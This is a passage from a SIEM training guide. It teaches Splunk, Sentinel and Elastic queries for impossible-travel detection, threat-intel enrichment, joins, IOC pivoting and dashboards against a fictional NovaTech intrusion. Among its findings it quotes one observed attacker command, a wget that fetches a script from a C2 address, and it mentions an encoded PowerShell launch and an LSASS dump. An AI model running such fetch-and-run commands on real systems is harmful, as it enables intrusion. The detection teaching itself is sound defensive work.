| transaction host maxspan=1m startswith=eval(step=="1_word") endswith=eval(step=="3_net")
| table _time host duration eventcount step DestinationIp DestinationPort
```

**Result (all three):** WS-ANITA. Word at 09:12:31 → PowerShell (`-enc`) at 09:12:44 → connection to **192.0.2.50:80** at 09:12:46. Total: 15 seconds.

---

## 10.8 Impossible travel

**Idea:** for each user's consecutive successful sign-ins, compute **distance ÷ time**. A speed faster than a plane (~900 km/h) is "impossible". The likely cause is a stolen password, session or token.

**Sentinel (KQL)**: `prev()` + `geo_distance_2points()`:

```kql
SigninLogs
| where ResultType == "0"
| extend Lat = toreal(LocationDetails.geoCoordinates.latitude),
         Lon = toreal(LocationDetails.geoCoordinates.longitude),
         City = tostring(LocationDetails.city)
| sort by UserPrincipalName asc, TimeGenerated asc
| extend PrevUser = prev(UserPrincipalName), PrevTime = prev(TimeGenerated),
         PrevLat = prev(Lat), PrevLon = prev(Lon), PrevCity = prev(City)
| where UserPrincipalName == PrevUser and City != PrevCity
| extend Km = round(geo_distance_2points(PrevLon, PrevLat, Lon, Lat) / 1000, 0),     // longitude first!
         Minutes = round((TimeGenerated - PrevTime) / 1m, 1)
| extend SpeedKmh = round(Km / (Minutes / 60.0), 0)
| where SpeedKmh > 900
| project UserPrincipalName, PrevCity, PrevTime, City, TimeGenerated, Km, Minutes, SpeedKmh, IPAddress
```

**Splunk**: `streamstats` for "previous", then the haversine formula in `eval`:

```spl
index=cloud sourcetype=novatech:signin ResultType=0
| eval lat='LocationDetails.geoCoordinates.latitude', lon='LocationDetails.geoCoordinates.longitude', city='LocationDetails.city'
| sort 0 UserPrincipalName _time
| streamstats current=f window=1 last(_time) AS prev_time last(lat) AS plat last(lon) AS plon last(city) AS pcity BY UserPrincipalName
| where isnotnull(prev_time) AND city!=pcity
| eval dlat=(lat-plat)*pi()/180, dlon=(lon-plon)*pi()/180
| eval a=pow(sin(dlat/2),2) + cos(plat*pi()/180)*cos(lat*pi()/180)*pow(sin(dlon/2),2)
| eval km=round(6371*2*atan2(sqrt(a), sqrt(1-a))), minutes=round((_time-prev_time)/60,1), kmh=round(km/(minutes/60))
| where kmh > 900
| table UserPrincipalName pcity prev_time city _time km minutes kmh
```

(Field names containing dots must be in **single quotes** inside `eval`. For data with only IPs, use `| iplocation IPAddress` to get lat/lon, city and country from Splunk's bundled GeoIP database.)

**Elastic (ES|QL)**: no previous-row function, so use "more than one country in a short window":

```esql
FROM novatech-signin
| WHERE event.outcome == "success"
| EVAL window = DATE_TRUNC(2 hours, @timestamp)
| STATS countries = COUNT_DISTINCT(source.geo.country_iso_code), cities = VALUES(source.geo.city_name) BY user.name, window
| WHERE countries > 1
```

(ES|QL also has `ST_DISTANCE()` for two points in the **same** row. Elastic's ML jobs and the Entra ID integration's prebuilt rules can also flag rare locations.)

**Result (KQL/SPL):**

| User | From | At | To | At | Km | Minutes | Speed km/h |
|------|------|----|----|----|---:|--------:|-----------:|
| anita.sharma@ | Bengaluru | 08:55:10 | **Amsterdam** | 09:48:30 | ≈7,700 | 53.3 | **≈8,660** |
| anita.sharma@ | Amsterdam | 09:52:30 | Bengaluru | 12:10:10 | ≈7,700 | 137.7 | ≈3,355 |

ES|QL result: `anita.sharma@novatech.example`, window 08:00, countries = 2, cities = [Amsterdam, Bengaluru].

Karan's Bengaluru → Mumbai hop (~845 km in 101 minutes ≈ 500 km/h) stays under the threshold. That is plausible for a flight, and the real cause here is mobile network geolocation. **VPNs and mobile carriers are the main false-positive sources** for this detection, so tune with known VPN egress IPs and a watchlist of travelling users.

---

## 10.9 Practice

1. For each workstation, show the first and last logon time per day (business-hours profile).
2. Find Windows logons (4624) between 18:00 and 03:30 UTC that are **not** by `svc_backup`.
3. Measure the time between the first discovery command (09:40:02) and the LSASS dump. *(About 25 minutes.)*
4. Write an EQL sequence: `rundll32.exe` accessing `lsass.exe` followed by file creation of `*.dmp` within 10 seconds (Sysmon 10 then 11).
5. Turn the beaconing query into "top 10 most regular pairs" without the `jitter < 0.1` filter, and explain each of the top 3.

### Remember it

```
Previous event   SPL streamstats current=f last(x) BY key   |  KQL sort + prev(x)        |  ES|QL ✗ (use ML/transforms/EQL)
Sessions         SPL transaction key maxpause=5m             |  KQL row_window_session()  |  ES|QL BUCKET windows
A then B         SPL stats + conditions / transaction        |  KQL let + join + time     |  EQL sequence by key with maxspan
Distance         SPL haversine eval / iplocation             |  KQL geo_distance_2points(lon1,lat1,lon2,lat2)
Time math        SPL _time arithmetic, relative_time, strftime  |  KQL ago(), bin(), datetime_diff()  |  ES|QL NOW(), DATE_TRUNC, DATE_DIFF
```


<div style="page-break-before: always"></div>

# Chapter 11 — Lookups, Joins and Enrichment

An IP address alone means little. "**192.0.2.50 — known C2 server, contacted by Anita's Finance laptop AND the public web server**" means a lot. Enrichment adds **context**: threat intel, asset owner, user department, criticality. Joins **connect** different data sources.

| Need | SPL | ES\|QL | KQL (Kusto) / Sentinel |
|------|-----|-------|------------------------|
| Small reference table | Lookup (CSV / KV store) | Lookup index (`index.mode: lookup`) / enrich policy | **Watchlist** / `datatable` / `externaldata` / a table |
| Read the table | `\| inputlookup x.csv` | `FROM lookup-index` | `_GetWatchlist('x')` / table name |
| Enrich events | `\| lookup x key AS field OUTPUT cols` | `\| LOOKUP JOIN idx ON key` / `\| ENRICH policy ON key` | `\| lookup (T) on key` / `\| join kind=leftouter` |
| Write a table | `\| outputlookup x.csv` | index the results (`_bulk`) | Watchlist upload / `.set-or-append` (ADX) |
| Join two searches | `\| join type=inner key [search ...]` (limited) | `LOOKUP JOIN` (left join to a lookup index) | `\| join kind=... (T2) on key` |
| Stack results | `\| append [search ...]` / `multisearch` | `FROM a, b` | `union A, B` |
| Filter by another search | subsearch `[search ... \| fields key]` | — (two steps, or LOOKUP JOIN + WHERE) | `where key in ((T2 \| project key))` |

---

## 11.1 Look at the reference data

```spl
| inputlookup threat_intel.csv
```

```esql
FROM novatech-threatintel
```

```kql
ThreatIntel                         // Sentinel: _GetWatchlist('ThreatIntel')
```

All three return the 10 rows from Chapter 4.

**Where reference data lives**

* **Splunk:** CSV files in an app's `lookups/` folder plus a **lookup definition** in `transforms.conf` (`[threat_intel] filename = threat_intel.csv`), or the **KV store** for large or frequently updated tables. Splunk ES manages threat intel with its own framework (`threatintel` data model / `| from datamodel:...`).
* **Elastic:** a normal index used as (a) an **enrich policy** source (for `ENRICH` and the ingest `enrich` processor) or (b) a **lookup-mode index** (`index.mode: lookup`, single shard) for ES|QL `LOOKUP JOIN` (8.18/9.0+). Elastic Security stores threat intel in `logs-ti_*` indices from the **Threat Intel** integrations.
* **Sentinel:** **Watchlists** (CSV upload, up to a few MB in the UI; larger via Azure Storage) queried with `_GetWatchlist('alias')`. Each row also gets a `SearchKey` column (the key you chose at upload). **Threat-intel indicators** live in the TI tables (`ThreatIntelIndicators`, older `ThreatIntelligenceIndicator`) and are matched by the built-in **TI map** analytics rules.

---

## 11.2 Threat-intel matching: firewall traffic against IOCs

**Question: which firewall connections went to a known-bad IP?**

**Splunk**

```spl
index=network sourcetype=novatech:fw
| lookup threat_intel indicator AS dst_ip OUTPUT threat confidence
| where isnotnull(threat)
| stats count values(src_ip) AS sources BY dst_ip threat confidence action
```

`lookup <definition> <lookup_field> AS <event_field> OUTPUT <fields>`. Use `OUTPUTNEW` to avoid overwriting fields that already exist.

**Elastic: `LOOKUP JOIN`** (9.x)

```esql
FROM novatech-firewall
| EVAL indicator = TO_STRING(destination.ip)          // join keys must have the same name and type
| LOOKUP JOIN novatech-threatintel ON indicator
| WHERE threat IS NOT NULL
| STATS conns = COUNT(*), sources = VALUES(source.ip) BY indicator, threat, confidence, event.action
```

**Elastic: `ENRICH`** (older method, needs an enrich policy):

```json
PUT _enrich/policy/novatech-ti
{ "match": { "indices": "novatech-threatintel", "match_field": "indicator",
             "enrich_fields": ["indicator_type", "threat", "confidence"] } }

POST _enrich/policy/novatech-ti/_execute
```

```esql
FROM novatech-firewall
| EVAL indicator = TO_STRING(destination.ip)
| ENRICH novatech-ti ON indicator WITH threat, confidence
| WHERE threat IS NOT NULL
| STATS conns = COUNT(*) BY indicator, threat
```

(An enrich policy is a **snapshot**. Re-run `_execute` after the source index changes. `LOOKUP JOIN` always reads the current data.)

**Sentinel (KQL)**

```kql
let TI = ThreatIntel;      // Sentinel: let TI = _GetWatchlist('ThreatIntel');
CommonSecurityLog
| lookup kind=inner TI on $left.DestinationIP == $right.indicator
| summarize Conns = count(), Sources = make_set(SourceIP) by DestinationIP, threat, confidence, DeviceAction
```

**Result**

| Destination | Threat | Confidence | Action | Conns | Sources |
|-------------|--------|-----------:|--------|------:|---------|
| 192.0.2.50 | C2 server (beacon) | 90 | allow | 167 | **10.10.2.21, 10.10.3.10** |
| 192.0.2.80 | Exfiltration endpoint | 80 | allow | 12 | 10.10.2.21 |

**Important finding:** `10.10.3.10` is **web-prod-01**. The Linux server contacted the **same C2 server** (`wget http://192.0.2.50/x.sh` at 02:26). The SSH intrusion and the Windows phishing intrusion are **one campaign**. Enrichment connected two incidents that looked unrelated.

Match the **source** side too (`indicator AS src_ip` / `$left.SourceIP`). You get 198.51.100.150 (461 events: 400 denied scan + 61 RDP) and 198.51.100.77 (40 SSH sessions).

> **`lookup` vs `join` in KQL:** `lookup` is optimised for a **small dimension table on the right** (it is broadcast to every node) and defaults to `leftouter`. Use it for enrichment. Use `join` for two large fact tables.

---

## 11.3 Matching domains and hashes

**DNS against TI domains** (match on the registered domain):

```spl
index=network sourcetype=novatech:dns
| eval reg_domain = mvjoin(mvindex(split(query, "."), -2, -1), ".")
| lookup threat_intel indicator AS reg_domain OUTPUT threat
| where isnotnull(threat)
| stats count BY reg_domain threat client_ip
```

```esql
FROM novatech-dns
| EVAL indicator = dns.question.registered_domain
| LOOKUP JOIN novatech-threatintel ON indicator
| WHERE threat IS NOT NULL
| STATS queries = COUNT(*) BY indicator, threat, source.ip
```

```kql
let TI = ThreatIntel | where indicator_type == "domain";
DnsEvents
| extend RegDomain = strcat_array(array_slice(split(Name, "."), -2, -1), ".")
| join kind=inner TI on $left.RegDomain == $right.indicator
| summarize Queries = count() by RegDomain, threat, ClientIP
```

| Domain | Threat | Client | Queries |
|--------|--------|--------|--------:|
| cdn-update-svc.com | Malware download domain | 10.10.2.21 | 1 |
| cloudsync-dns.net | DNS tunnelling domain | 10.10.2.21 | 300 |

**File hashes against TI** (Sysmon `Hashes` = `SHA256=<UPPERCASE>`. TI has lowercase, so normalise case):

```spl
index=windows sourcetype=novatech:sysmon EventID=1
| rex field=Hashes "SHA256=(?<sha256>[A-F0-9]{64})"
| eval sha256 = lower(sha256)
| lookup threat_intel indicator AS sha256 OUTPUT threat
| where isnotnull(threat)
| table _time host Image threat
```

```kql
Sysmon_CL
| where EventID == 1
| extend Sha256 = tolower(extract(@"SHA256=([A-F0-9]{64})", 1, Hashes))
| join kind=inner (ThreatIntel | where indicator_type == "sha256") on $left.Sha256 == $right.indicator
| project TimeGenerated, Computer, Image, threat
```

```esql
FROM novatech-sysmon
| WHERE event.code == "1"
| EVAL indicator = process.hash.sha256
| LOOKUP JOIN novatech-threatintel ON indicator
| WHERE threat IS NOT NULL
| KEEP @timestamp, host.name, process.executable, threat
```

Result: `2026-03-11 09:13:02, WS-ANITA, C:\Users\anita.sharma\AppData\Roaming\svchost-upd.exe, Loader implant`.

---

## 11.4 Asset and identity enrichment

**Question: when `admin.it` logged on, which machine and which owner did the logon come from?**

```spl
index=windows sourcetype=novatech:winsec EventID=4624 TargetUserName="admin.it"
| lookup assets ip AS IpAddress OUTPUT host AS src_host owner AS src_owner department AS src_dept
| table _time host IpAddress src_host src_owner src_dept LogonType AuthenticationPackageName
```

```esql
FROM novatech-windows
| WHERE event.code == "4624" AND user.name == "admin.it"
| RENAME host.name AS target_host                  // keep it: the lookup index also has host.name
| EVAL host.ip = source.ip
| LOOKUP JOIN novatech-assets ON host.ip
| KEEP @timestamp, target_host, source.ip, host.name, owner, department
```

> `LOOKUP JOIN` **overwrites** fields with the same name. Our lookup index has `host.name`, so we renamed the event's own `host.name` first. Real ES|QL gotcha.

```kql
let Assets = Assets;                  // Sentinel: _GetWatchlist('Assets')
SecurityEvent
| where EventID == 4624 and TargetUserName == "admin.it"
| lookup kind=leftouter (Assets | project ip, SrcHost = host, SrcOwner = owner, SrcDept = department) on $left.IpAddress == $right.ip
| project TimeGenerated, Computer, IpAddress, SrcHost, SrcOwner, SrcDept, LogonType, AuthenticationPackageName
```

| Time (UTC) | Target | From IP | From host | Owner | Dept |
|-----------|--------|---------|-----------|-------|------|
| 03-10 04:07 → 03-11 08:57 (7 logons) | WIN-DC01 / WIN-FS01 | 10.10.2.22 | WS-RAHUL | rahul.verma | IT |
| **03-11 10:30:05** | **WIN-FS01** | **10.10.2.21** | **WS-ANITA** | **anita.sharma** | **Finance** |
| **03-11 10:41:10** | **WIN-DC01** | **10.10.2.21** | **WS-ANITA** | **anita.sharma** | **Finance** |
| 03-11 11:24:33 | WIN-DC01 | 10.10.2.22 | WS-RAHUL | rahul.verma | IT |

"IT admin account used from a **Finance** user's laptop" is a sentence a manager understands at once. That is the value of enrichment. A good detection rule: *privileged account logon from a host whose owner is not in IT*.

**Automatic lookups:** in Splunk, `props.conf` `LOOKUP-assets = assets ip AS src OUTPUT owner department` enriches every search automatically. Splunk ES's **Asset & Identity framework** does this at scale. In Elastic, an ingest `enrich` processor adds the fields at index time. In Sentinel, put the enrichment in a saved **function** or the analytics rule.

---

## 11.5 Joins

### KQL join kinds (asked in Sentinel interviews)

| `kind=` | Returns | Typical use |
|---------|---------|-------------|
| **`innerunique`** (**default!**) | Inner join, but **left keys are de-duplicated first** | Surprises people: duplicate left rows disappear |
| `inner` | All matching combinations | Most correlation queries. **Always write `kind=inner` explicitly** |
| `leftouter` | All left rows + matches (nulls if none) | Enrichment |
| `rightouter`, `fullouter` | All right / all rows | Reconciliation |
| `leftanti` | Left rows with **no** match | "Seen in A but not in B" (for example, hosts not sending logs, IOCs never seen) |
| `rightanti` | Right rows with no match | |
| `leftsemi` | Left rows **that have** a match (left columns only) | Filtering |
| `rightsemi` | Right rows that have a match | |

Tiny demo you can run in ADX (no tables needed):

```kql
let A = datatable(ip:string, host:string) ["10.0.0.1","pc1", "10.0.0.1","pc1-dup", "10.0.0.2","pc2"];
let B = datatable(ip:string, bad:bool) ["10.0.0.1", true, "10.0.0.9", true];
A | join B on ip                     // innerunique → 1 row  (pc1 only; pc1-dup dropped!)
// A | join kind=inner B on ip       // → 2 rows (pc1, pc1-dup)
// A | join kind=leftanti B on ip    // → pc2
```

**Performance rule:** put the **smaller** table on the **left** of `join` (or use `hint.strategy=broadcast` when the right side is small). Filter and `project` both sides **before** joining, and **`summarize` before join** when you can.

### Splunk `join`: and why experts avoid it

```spl
index=linux sourcetype=linux_secure ssh_result=Accepted
| join type=inner src
    [ search index=linux sourcetype=linux_secure ssh_result=Failed
      | stats count AS failures BY src
      | where failures >= 10 ]
| table _time host user src failures
```

Result: 2 rows (deploy and sysupdate from 198.51.100.77, failures = 120).

Limits: the subsearch returns at most **50,000 rows** and has a time limit (default **60 seconds**). Beyond that, results are **silently truncated**. `join` runs on the search head. **Prefer `stats` over a combined search** (Chapter 10.6) or `lookup`. Saying this in an interview is a plus.

### ES|QL

ES|QL's join is **`LOOKUP JOIN`**: a **left outer join** against a **lookup-mode index**. There is no general "join two big indices" in ES|QL, by design (it is not a relational database). For event-to-event correlation in Elastic use **EQL sequences**, **`STATS ... BY` over multiple indices** (`FROM a, b`), or **transforms**.

---

## 11.6 Subsearches / "in" filters

**Question: every firewall event to any IP that the malicious domain resolved to.**

```spl
index=network sourcetype=novatech:fw
    [ search index=network sourcetype=novatech:dns query="cdn-update-svc.com"
      | fields answer | rename answer AS dst_ip ]
| stats count BY src_ip dst_ip dst_port
```

The subsearch in `[ ]` runs **first**. Its result becomes `(dst_ip="192.0.2.50")` and is pasted into the outer search. `| format` shows what it expands to.

```kql
let BadIPs = DnsEvents | where Name == "cdn-update-svc.com" | distinct IPAddresses;
CommonSecurityLog
| where DestinationIP in (BadIPs)
| summarize count() by SourceIP, DestinationIP, DestinationPort
```

```esql
// ES|QL: run the DNS query first, then plug the answer in (or LOOKUP JOIN against a lookup index you maintain)
FROM novatech-firewall
| WHERE destination.ip == TO_IP("192.0.2.50")
| STATS count = COUNT(*) BY source.ip, destination.ip, destination.port
```

| src | dst | port | count |
|-----|-----|-----:|------:|
| 10.10.2.21 | 192.0.2.50 | 443 | 165 |
| 10.10.2.21 | 192.0.2.50 | 80 | 1 |
| 10.10.3.10 | 192.0.2.50 | 80 | 1 |

---

## 11.7 Union / append: one IOC across every log source

**Question: where does `192.0.2.50` appear anywhere?** This is the "**pivot on an IOC**" step of every investigation.

```spl
index=* "192.0.2.50"
| stats count min(_time) AS first max(_time) AS last BY index sourcetype
| convert ctime(first) ctime(last)
```

```kql
search "192.0.2.50"
| summarize Count = count(), First = min(TimeGenerated), Last = max(TimeGenerated) by $table
```

(Better for production: an explicit `union` of the tables and columns you care about. `search` scans everything.)

```kql
union
  (CommonSecurityLog | where DestinationIP == "192.0.2.50" | extend Src = "Firewall"),
  (DnsEvents         | where IPAddresses has "192.0.2.50" | extend Src = "DNS"),
  (Sysmon_CL         | where DestinationIp == "192.0.2.50" or QueryResults == "192.0.2.50" | extend Src = "Sysmon"),
  (Syslog            | where SyslogMessage has "192.0.2.50" | extend Src = "Linux")
| summarize Count = count(), First = min(TimeGenerated), Last = max(TimeGenerated) by Src
```

```
"192.0.2.50"                                       ← Kibana KQL on data view novatech-* (free-text, all fields)
```

| Source | Count | First (UTC) | Last (UTC) |
|--------|------:|-------------|------------|
| Linux (auth.log `wget`) | 1 | 03-11 02:26:10 | 03-11 02:26:10 |
| DNS (answer) | 1 | 03-11 09:12:45 | 03-11 09:12:45 |
| Sysmon (DNS query + network) | 12 | 03-11 09:12:45 | 03-11 09:24:09 |
| Firewall | 167 | 03-11 02:26:10 | 03-11 11:59:09 |

The very **first** contact with the C2 came from the **Linux** server at 02:26, seven hours before the phishing document was opened. This is the kind of insight that makes an incident report strong.

**Splunk append variants:**

* `append [search ...]`: adds rows from a subsearch (subsearch limits apply).
* `multisearch [search A] [search B]`: runs streaming searches in parallel, with no limits.
* `appendcols`: adds columns, row by row.

---

## 11.8 Writing lookups / watchlists: save your findings

**Question: save all attacker IPs into a reusable list.**

```spl
index=linux sourcetype=linux_secure ssh_result=Failed
| stats count BY src | where count >= 20
| eval reason = "ssh-bruteforce", added = strftime(now(), "%F")
| outputlookup append=true blocked_ips.csv
```

Later: `index=network [| inputlookup blocked_ips.csv | fields src | rename src AS src_ip]`.

**Sentinel:** Watchlists → **New** → upload a CSV (alias `BlockedIPs`, SearchKey `ip`), or create/update one with the API or a playbook. Use it with `_GetWatchlist('BlockedIPs')`. In ADX you can save query results to a table:

```kql
.set-or-append BlockedIPs <| SshAuth | where SshResult == "Failed" | summarize n = count() by SrcIP | where n >= 20
```

**Elastic:** index the rows (`POST novatech-blocked/_doc {...}`) or create an alert-driven list. Elastic Security also has **Value lists** (Rules → Manage value lists) used in rule **exceptions** (for example, "never alert on these scanner IPs").

---

## 11.9 Practice

1. Enrich every Windows 4688 event with the user's department from `users.csv`. Which departments ran `net.exe`?
2. Use a `leftanti` join to list assets in `Assets` that sent **no** Windows logs. *(db-prod-01 and web-prod-01 are Linux, so they appear. That is the right answer.)*
3. With a subsearch, find every Linux log line from IPs that also appear in the nginx log. *(No overlap: different attackers.)*
4. Use `union` to build a single timeline (time, source, host, summary) of everything WS-ANITA / 10.10.2.21 did between 09:12 and 09:14.

### Remember it

```
SPL    | lookup threat_intel indicator AS dst_ip OUTPUT threat       | inputlookup x.csv | outputlookup x.csv
       subsearch [search ... | fields f]  (limits!)   prefer stats over join
ES|QL  | LOOKUP JOIN lookup-index ON same_name_field   (left join; overwrites same-named fields)
       | ENRICH policy ON field WITH a, b               (policy must be executed)
KQL    | lookup kind=leftouter (T) on $left.a == $right.b        (small right table)
       | join kind=inner (T) on key   ← always say kind=; default is innerunique
       | where x in ((T | project x))   union A, B   _GetWatchlist('alias')
```


<div style="page-break-before: always"></div>

# Chapter 12 — Visualisations and Dashboards

A SOC dashboard has to answer "**are we OK right now, and where should I look?**" in about 5 seconds. This chapter covers how each SIEM turns queries into charts and dashboards, and builds the **same NovaTech SOC overview** in all three.

---

## 12.1 Pick the right chart

| Question | Chart | Example |
|----------|-------|---------|
| How many right now? | **Single value / metric** (with trend) | Failed logons today: 257 |
| How does it change over time? | **Line / area / column over time** | Auth failures per hour |
| Who/what are the biggest? | **Bar** (sorted, horizontal for long labels) | Top 10 denied source IPs |
| What is the split? (2–5 parts only) | Pie/donut, or better a stacked bar | Allowed vs denied |
| Two dimensions? | **Heat map** / table | Hour of day × day of week |
| Where in the world? | **Map** | Sign-in locations |
| The details? | **Table** with drill-down | TI matches |

Rules of thumb: time always on the x-axis. Sort bars. Avoid pies with many slices. Use a **log scale** for heavy-tailed data (bytes). Use red only for "bad". Show the time range and "last refreshed". Every panel should lead to an action (drill down to the raw events).

---

## 12.2 Splunk

### From search to chart

Any search that ends in a **transforming command** (`stats`, `chart`, `timechart`, `top`) can be drawn. Run it, then open the **Visualization** tab and pick a chart type.

```spl
index=linux sourcetype=linux_secure ssh_result=Failed
| timechart span=1h count BY src limit=5 useother=true
```

| Command | Gives you |
|---------|-----------|
| `timechart span=1h count BY f` | Lines/columns over time, one series per value |
| `chart count OVER x BY y` | Grouped/stacked bars |
| `stats count BY f \| sort - count \| head 10` | Bar chart / table |
| `top limit=10 f` | Bar with count + percent |
| `iplocation src \| geostats count BY ...` | Cluster map (uses `lat`/`lon` from iplocation) |
| `stats count BY Country \| geom geo_countries featureIdField=Country` | Choropleth (filled countries) |
| `timechart count \| predict count` | Forecast with confidence band |
| `makeresults \| eval ...` | Generate test data for a panel |

Single value with trend and sparkline:

```spl
index=windows sourcetype=novatech:winsec EventID=4625
| timechart span=1h count
```

(choose **Single Value**: it shows the last bucket, the trend versus the previous bucket, and a sparkline)

### Dashboards

Splunk has two dashboard frameworks:

| | **Dashboard Studio** (current) | **Classic (Simple XML)** |
|-|-------------------------------|--------------------------|
| Definition | JSON | XML |
| Layout | Absolute (pixel-perfect, images, shapes) or grid | Rows and panels |
| Data | `dataSources` (`ds.search`, `ds.chain` for post-processing a base search) | `<search>` per panel, `<search base="...">` post-process |
| Inputs | Time picker, dropdowns, multiselect, text → **tokens** `$token$` | Same with `<input>` |

A minimal **Simple XML** dashboard (paste into *Dashboards → Create → Classic → Source*):

```xml
<form version="1.1" theme="dark">
  <label>NovaTech SOC Overview</label>
  <fieldset submitButton="false">
    <input type="time" token="tr"><default><earliest>0</earliest><latest></latest></default></input>
  </fieldset>
  <row>
    <panel><title>Failed logons (Windows + Linux)</title>
      <single><search>
        <query>(index=windows EventID=4625) OR (index=linux ssh_result=Failed) | stats count</query>
        <earliest>$tr.earliest$</earliest><latest>$tr.latest$</latest>
      </search></single>
    </panel>
    <panel><title>Top denied sources</title>
      <chart><search>
        <query>index=network sourcetype=novatech:fw action=deny | top limit=10 src_ip</query>
        <earliest>$tr.earliest$</earliest><latest>$tr.latest$</latest>
      </search><option name="charting.chart">bar</option>
      <drilldown><link target="_blank">search?q=index=network src_ip=$click.value$</link></drilldown></chart>
    </panel>
  </row>
</form>
```

Key ideas:

* **Tokens** (`$tr.earliest$`, `$click.value$`) pass values between inputs, panels and drill-downs.
* A **base search + post-process** (`<search id="base">` then `<search base="base">`) runs the expensive search once and shares it across panels.
* **Scheduled reports / accelerated searches** keep heavy panels fast.

Dashboard Studio JSON looks like this (shortened):

```json
{
  "dataSources": {
    "ds_fail": { "type": "ds.search", "options": { "query": "index=windows EventID=4625 | timechart span=1h count" } }
  },
  "visualizations": {
    "viz_fail": { "type": "splunk.line", "dataSources": { "primary": "ds_fail" }, "title": "Failed logons / hour" }
  },
  "inputs": { "input_time": { "type": "input.timerange", "options": { "token": "tr" } } },
  "layout": { "type": "grid", "structure": [ { "item": "viz_fail", "position": { "x": 0, "y": 0, "w": 600, "h": 300 } } ] }
}
```

---

## 12.3 Elastic (Kibana)

### Tools

| Tool | Use |
|------|-----|
| **Lens** | Drag-and-drop charts (default choice). Bar, line, area, metric, table, pie, heat map, gauge, tag cloud |
| **ES\|QL charts** | Run ES\|QL in Discover → the result is charted automatically → "Save to dashboard" |
| **Maps** | Layers from `geo_point` fields (documents, clusters, heat map, choropleth) |
| **TSVB / Vega / Aggregation-based** | Older or advanced options (Vega = fully custom) |
| **Discover saved search** | A table of documents on a dashboard |
| **Controls** | Dashboard filters: options list, range slider, time slider |

### Build a Lens panel (steps you can describe in an interview)

1. **Dashboards → Create → Create visualization** (opens Lens).
2. Pick the data view `novatech-*`. Set the query bar to `event.code : "4625" or system.auth.ssh.event : "Failed"`.
3. Drag `@timestamp` to the canvas → date histogram on the X-axis. **Count** goes on the Y-axis.
4. Drag `host.name` to **Break down by** → one series per host.
5. Save and return → the panel is on the dashboard.

ES|QL equivalent (Discover → ES|QL mode; the chart appears above the table):

```esql
FROM novatech-windows, novatech-linux
| WHERE event.code == "4625" OR system.auth.ssh.event == "Failed"
| STATS failures = COUNT(*) BY hour = BUCKET(@timestamp, 1 hour), host.name
```

### Maps

**Maps → Add layer → Documents** → data view `novatech-signin` → geospatial field `source.geo.location` → style by `event.outcome` (green = success, red = failure). Amsterdam and Frankfurt stand out immediately against a Bengaluru cluster.

### Dashboard features

* **Filters and the query bar** apply to every panel. Pinned filters follow you across apps.
* **Drilldowns:** "Go to Discover" or a URL/dashboard drilldown with the clicked value.
* **Elastic Security** ships ready-made views (**Overview**, **Hosts**, **Network**, **Users**, **Entity analytics**) built on ECS fields. That is a big reason to normalise to ECS.

---

## 12.4 Microsoft Sentinel

### `render` in Logs

```kql
SshAuth
| where SshResult == "Failed"
| summarize Failures = count() by bin(TimeGenerated, 1h), SrcIP
| render timechart
```

| `render` | For |
|----------|-----|
| `timechart` / `areachart` / `linechart` | Time series |
| `columnchart` / `barchart` | Categories (`with (kind=stacked)`) |
| `piechart` | Small splits |
| `scatterchart` | Correlations, and maps in ADX (`with (kind=map)` using longitude/latitude columns) |
| `table` / `card` | Default grid / single value |

`render` works in Sentinel Logs, Defender Advanced Hunting and ADX. Workbooks use their own visualisation settings instead.

### Workbooks (Sentinel dashboards)

**Sentinel → Workbooks → Add workbook → Edit**, then add steps:

1. **Parameters**: `TimeRange` (time picker), `Computer` (dropdown from a query: `SecurityEvent | distinct Computer`).
2. **Query** step: write KQL. Use parameters as `{TimeRange}` and `{Computer}`:
   ```kql
   SecurityEvent
   | where TimeGenerated {TimeRange} and Computer in ({Computer})
   | where EventID == 4625
   | summarize count() by bin(TimeGenerated, 1h), Computer
   ```
   Set the visualisation to *Time chart*.
3. **Tiles**, **Grid** (with heat-map columns and thresholds), **Map** (by lat/long or country), **Graph**, **Text** (markdown) steps.
4. **Links/tabs** and **conditional visibility** to build multi-page workbooks.
5. **Save** (choose a resource group). Pin tiles to an Azure dashboard if needed.

Install ready-made workbooks from the **Content hub** (for example, *Microsoft Entra ID Sign-in logs*, *Windows Security Events*, *Threat Intelligence*). Then customise them. Workbooks are stored as JSON and can be deployed as code (ARM/Bicep).

---

## 12.5 The NovaTech SOC overview: six panels, three SIEMs

### Panel 1: Failed authentications (single value)

```spl
(index=windows sourcetype=novatech:winsec EventID=4625) OR (index=linux ssh_result=Failed) OR (index=cloud ResultType!=0)
| stats count
```

```esql
FROM novatech-windows, novatech-linux, novatech-signin
| WHERE event.code == "4625" OR system.auth.ssh.event == "Failed" OR (event.outcome == "failure" AND azure.signinlogs.result_type IS NOT NULL)
| STATS failed = COUNT(*)
```

```kql
union (SecurityEvent | where EventID == 4625),
      (SshAuth | where SshResult == "Failed"),
      (SigninLogs | where ResultType != "0")
| count
```

**257** (Windows 64 + Linux 165 + Entra ID 28).

### Panel 2: Auth failures per hour by source (stacked columns)

```spl
(index=windows EventID=4625) OR (index=linux ssh_result=Failed) OR (index=cloud ResultType!=0)
| eval source = case(index=="windows","Windows", index=="linux","Linux SSH", index=="cloud","Entra ID")
| timechart span=1h count BY source
```

```kql
union (SecurityEvent | where EventID == 4625 | extend Src = "Windows"),
      (SshAuth | where SshResult == "Failed" | extend Src = "Linux SSH"),
      (SigninLogs | where ResultType != "0" | extend Src = "Entra ID")
| summarize count() by bin(TimeGenerated, 1h), Src
| render columnchart with (kind=stacked)
```

Lens: bar (stacked), X `@timestamp`, Y Count, breakdown by `_index`.

Spikes you'll see: **03-10 22:00 Windows (60)** RDP brute force, **03-11 02:00 Linux SSH (120)**, **03-11 03:00 Entra ID (22)** spray. Three attacks, three colours, one glance.

### Panel 3: Top denied sources (bar)

```spl
index=network sourcetype=novatech:fw action=deny | top limit=10 src_ip
```

```esql
FROM novatech-firewall | WHERE event.action == "deny"
| STATS denied = COUNT(*) BY source.ip | SORT denied DESC | LIMIT 10
```

```kql
CommonSecurityLog | where DeviceAction == "deny"
| summarize Denied = count() by SourceIP | top 10 by Denied | render barchart
```

`198.51.100.150` (400) dominates. **`10.10.2.21` (5)** is the only **internal** host in the list: outbound blocks to `192.0.2.66:4444`. Internal hosts in a "top denied" list deserve attention.

### Panel 4: Threat-intel hits (table)

Use the Chapter 11.2 lookup query. Columns: indicator, threat, sources, count, last seen.

### Panel 5: Sign-in map

```spl
index=cloud sourcetype=novatech:signin
| eval lat='LocationDetails.geoCoordinates.latitude', lon='LocationDetails.geoCoordinates.longitude'
| eval outcome = if(ResultType=0, "success", "failure")
| geostats latfield=lat longfield=lon count BY outcome
```

```kql
SigninLogs
